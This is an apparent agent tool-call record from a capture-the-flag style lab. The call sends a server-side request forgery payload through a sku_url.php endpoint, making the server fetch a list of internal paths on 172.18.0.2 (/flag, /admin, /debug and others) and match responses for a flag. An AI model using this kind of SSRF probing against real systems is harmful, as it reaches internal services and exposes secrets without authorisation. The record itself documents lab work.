# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"url":"http://172.18.0.2:4455{{params(p)}}"},"fuzztag":true,"identifier":"probe_172_18_0_2_endpoints","max-body-size":900,"max-requests":20,"method":"POST","regexp-match":"flag\\{|status|Phar|No data|404|Transfer|Valid","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"p":["/","/sku_transfer","/sku_validation","/sku_process","/sku_read","/flag","/flag.txt","/flag.php","/admin","/sku_flag","/sku_all","/sku_list","/index.php","/sku_read.php","/sku_process.php","/debug","/status"]}},"identifier":"probe_172_18_0_2_endpoints"}
```

